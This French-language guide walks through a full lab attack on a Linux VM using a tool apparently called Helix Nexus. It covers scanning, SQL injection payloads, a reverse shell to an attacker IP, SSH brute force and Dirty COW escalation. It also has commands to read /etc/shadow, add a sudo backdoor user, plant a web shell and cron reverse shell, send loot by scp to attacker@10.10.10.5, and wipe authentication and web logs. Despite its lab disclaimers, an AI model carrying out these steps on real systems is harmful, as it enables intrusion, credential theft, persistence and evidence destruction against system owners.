# Exemple de Scénario d'Attaque sur Machine Virtuelle

## ⚠️ Avertissement
**Ce guide est destiné UNIQUEMENT à des fins éducatives et de test dans des environnements de laboratoire contrôlés avec autorisation explicite.**

---

## 📋 Scénario : Attaque d'une VM Linux Vulnérable

### Contexte
- **Cible** : Machine virtuelle Linux (Ubuntu 18.04) avec services exposés
- **IP Cible** : `10.10.10.100`
- **Objectif** : Obtenir un shell root et maintenir la persistance

---

## Phase 1 : Reconnaissance (Orbite Recon)

### Étape 1.1 : Scan de ports initial
1. **Ouvrir la fenêtre "Recon Scanner"** dans Helix Nexus
2. **Lancer un scan Nmap** :
   - Cible : `10.10.10.100`
   - Ports : `1-65535` (scan complet)
   - Options : `-sV -sC` (détection de versions et scripts par défaut)

**Résultat attendu** :
```
PORT     STATE SERVICE    VERSION
22/tcp   open  ssh        OpenSSH 7.2p2
80/tcp   open  http       Apache httpd 2.4.18
443/tcp  open  ssl/http   Apache httpd 2.4.18
3306/tcp open  mysql      MySQL 5.7.30
```

### Étape 1.2 : Analyse des services web
1. **Ouvrir le navigateur** ou utiliser `curl` pour examiner le site web
2. **Identifier** :
   - Version d'Apache : `2.4.18` (potentiellement vulnérable)
   - Technologies : PHP, base de données MySQL
   - Pages découvertes : `/index.php`, `/admin.php`, `/login.php`

### Étape 1.3 : Enumération des services
1. **SSH** : Tester les connexions avec des credentials par défaut
2. **MySQL** : Tenter une connexion anonyme
3. **HTTP** : Analyser les headers, robots.txt, sitemap.xml

**Modules utilisables** :
- `recon-001` : Subdomain Takeover Scanner
- `recon-002` : Cloud Bucket Enumeration  
- `recon-003` : API Endpoint Discovery

---

## Phase 2 : Exploitation (Orbite Exploit)

### Scénario A : Exploitation via service web vulnérable

#### Option 1 : SQL Injection
1. **Identifier un point d'injection** :
   - Page `/login.php` avec paramètre `username` et `password`
   - Tester : `admin' OR '1'='1' --`

2. **Utiliser le module** :
   - Module : `custom-001` (Custom SQL Injection)
   - Cible : `10.10.10.100/login.php`
   - Payload : `admin' UNION SELECT 1,2,3,4,5 --`

3. **Résultat** :
   - ✅ Bypass de l'authentification
   - Accès au panneau d'administration
   - Extraction de données de la base MySQL

#### Option 2 : Exploitation d'une vulnérabilité RCE
1. **Détecter une vulnérabilité** :
   - Apache Struts 2.x avec CVE-2017-5638
   - Ou Log4j (CVE-2021-44228)

2. **Utiliser le module Metasploit** :
   - Module : `msf-002` (Apache Struts RCE) ou `msf-003` (Log4j RCE)
   - Cible : `10.10.10.100:80`
   - Payload : Reverse TCP Shell vers `10.10.10.5:4444`

3. **Résultat** :
   - ✅ Exécution de code à distance
   - Session shell établie
   - Accès utilisateur `www-data` ou `apache`

### Scénario B : Exploitation via SSH (Brute Force)

1. **Lancer une attaque brute force** :
   - Module : `brute-001` (SSH Brute Force)
   - Cible : `10.10.10.100:22`
   - Wordlist : `rockyou.txt` ou liste personnalisée

2. **Résultat attendu** :
   - ✅ Credentials trouvés : `admin:password123`
   - Connexion SSH réussie
   - Accès shell utilisateur

### Scénario C : Exploitation d'une vulnérabilité système

1. **Détecter une vulnérabilité kernel** :
   - Linux Kernel < 4.8 (Dirty COW)
   - Ou autre CVE système

2. **Utiliser le module** :
   - Module : `msf-007` (Linux Dirty COW)
   - Cible : `10.10.10.100`
   - Résultat : Escalade de privilèges vers root

---

## Phase 3 : Post-Exploitation (Orbite Post)

### Étape 3.1 : Stabilisation de la session

Une fois la session établie dans **ExploitWindow** :

1. **Vérifier les privilèges** :
   ```bash
   whoami
   id
   sudo -l
   ```

2. **Améliorer le shell** :
   ```bash
   python3 -c 'import pty; pty.spawn("/bin/bash")'
   export TERM=xterm
   ```

### Étape 3.2 : Escalade de privilèges

Si vous n'êtes pas root :

1. **Utiliser un module d'escalade** :
   - Module : `msf-007` (Linux Dirty COW) si kernel < 4.8
   - Ou : `msf-006` (Windows Privilege Escalation) pour Windows

2. **Méthodes alternatives** :
   - Exploiter des binaires SUID
   - Abuser de sudo mal configuré
   - Exploiter des cron jobs

### Étape 3.3 : Collecte d'informations

1. **Collecter des credentials** :
   - Module : `post-001` (Credential Dumping)
   - Extraire : `/etc/shadow`, clés SSH, tokens

2. **Enumération système** :
   ```bash
   uname -a
   cat /etc/passwd
   cat /etc/shadow
   ls -la /home/*
   ```

3. **Recherche de fichiers sensibles** :
   ```bash
   find / -name "*.key" -o -name "*.pem" -o -name "*password*" 2>/dev/null
   ```

### Étape 3.4 : Persistance

1. **Installer une backdoor** :
   - Module : `persist-002` (Linux Cron Persistence)
   - Créer un cron job qui établit un reverse shell périodique

2. **Créer un utilisateur backdoor** :
   ```bash
   useradd -m -s /bin/bash backdoor
   echo "backdoor:password123" | chpasswd
   usermod -aG sudo backdoor
   ```

3. **Installer un web shell** :
   - Module : `persist-003` (Web Shell Backdoor)
   - Placer un shell PHP dans `/var/www/html/shell.php`

### Étape 3.5 : Mouvement latéral (si réseau)

1. **Scanner le réseau interne** :
   ```bash
   nmap -sn 10.10.10.0/24
   ```

2. **Tenter un mouvement latéral** :
   - Module : `lateral-003` (SSH Key Reuse)
   - Réutiliser des clés SSH trouvées

3. **Pass-the-Hash (si Windows)** :
   - Module : `lateral-001` (Pass-the-Hash Attack)

---

## Phase 4 : Exfiltration et Nettoyage

### Étape 4.1 : Exfiltration de données

1. **Compresser les données sensibles** :
   ```bash
   tar -czf loot.tar.gz /etc/shadow /home/*/.ssh /var/www/html
   ```

2. **Transférer vers votre machine** :
   ```bash
   # Via SCP (si SSH disponible)
   scp loot.tar.gz attacker@10.10.10.5:/tmp/
   
   # Via HTTP (serveur web temporaire)
   python3 -m http.server 8080
   # Puis wget depuis votre machine
   ```

### Étape 4.2 : Nettoyage des traces

1. **Effacer les logs** :
   ```bash
   # Logs d'authentification
   > /var/log/auth.log
   > /var/log/secure
   
   # Logs web
   > /var/log/apache2/access.log
   > /var/log/apache2/error.log
   ```

2. **Modifier les timestamps** :
   ```bash
   touch -t 202301010000 /var/www/html/shell.php
   ```

---

## 📊 Utilisation dans Helix Nexus

### Workflow complet dans l'interface

1. **Ouvrir "Recon Scanner"** :
   - Lancer les scans de reconnaissance
   - Observer les résultats dans la timeline

2. **Ouvrir "Exploit Lab"** :
   - Sélectionner le module approprié
   - Entrer la cible : `10.10.10.100`
   - Cliquer sur "▶ Lancer"
   - Observer la progression dans la timeline

3. **Gérer les sessions** :
   - Une fois l'exploit réussi, une session apparaît
   - Cliquer sur la session pour ouvrir la console
   - Exécuter des commandes directement

4. **Post-Exploitation** :
   - Ouvrir "Post-Ops Window"
   - Utiliser les modules de persistance
   - Collecter les preuves

5. **Suivre la timeline** :
   - Tous les événements apparaissent en temps réel
   - Filtrer par orbite (Recon, Exploit, Post)

---

## 🎯 Exemple de Timeline d'Événements

```
[10:00:00] 🔍 Recon: Scan de ports lancé sur 10.10.10.100
[10:00:15] ✅ Recon: Ports découverts: 22, 80, 443, 3306
[10:00:30] 🔍 Recon: Service web analysé - Apache 2.4.18 détecté
[10:01:00] 🚀 Exploit: Module msf-002 lancé contre 10.10.10.100:80
[10:01:05] ⏳ Exploit: Exploitation en cours...
[10:01:08] ✅ Exploit: Session sess-123456 établie sur 10.10.10.100
[10:01:10] 💻 Session: Commande exécutée: whoami → www-data
[10:01:15] 🔐 Post: Escalade de privilèges tentée
[10:01:20] ✅ Post: Privilèges root obtenus
[10:01:25] 📁 Post: Credentials dumpé depuis /etc/shadow
[10:02:00] 🔒 Post: Persistance installée (cron job)
[10:02:30] 📤 Post: Exfiltration de données vers 10.10.10.5
```

---

## 🔧 Modules Recommandés par Scénario

### Pour une VM Linux standard :
- **Recon** : `recon-003` (API Endpoint Discovery)
- **Exploit** : `msf-002` (Apache Struts), `msf-003` (Log4j), `brute-001` (SSH)
- **Privilege** : `msf-007` (Dirty COW)
- **Persistence** : `persist-002` (Cron), `persist-003` (Web Shell)

### Pour une VM Windows :
- **Exploit** : `msf-001` (Windows SMB RCE)
- **Privilege** : `msf-006` (Windows Privilege Escalation)
- **Lateral** : `lateral-001` (Pass-the-Hash), `post-002` (LSASS Dump)
- **Persistence** : `persist-001` (Registry)

### Pour une VM avec services cloud :
- **Recon** : `recon-002` (Cloud Bucket Enumeration)
- **Exploit** : `cloud-001` (Container Escape), `cloud-002` (Kubernetes API)

---

## 💡 Conseils Pratiques

1. **Toujours commencer par la reconnaissance** : Ne pas attaquer à l'aveugle
2. **Documenter chaque étape** : Utiliser la timeline pour suivre vos actions
3. **Tester plusieurs vecteurs** : Si un exploit échoue, essayer un autre
4. **Maintenir la persistance** : Installer plusieurs méthodes de backdoor
5. **Rester discret** : Nettoyer les logs et masquer votre présence

---

## ⚠️ Rappel Important

Ce scénario est un exemple éducatif. Dans un environnement réel :
- Assurez-vous d'avoir une autorisation écrite
- Documentez toutes vos actions
- Respectez les règles d'engagement (ROE)
- Utilisez uniquement dans des laboratoires isolés












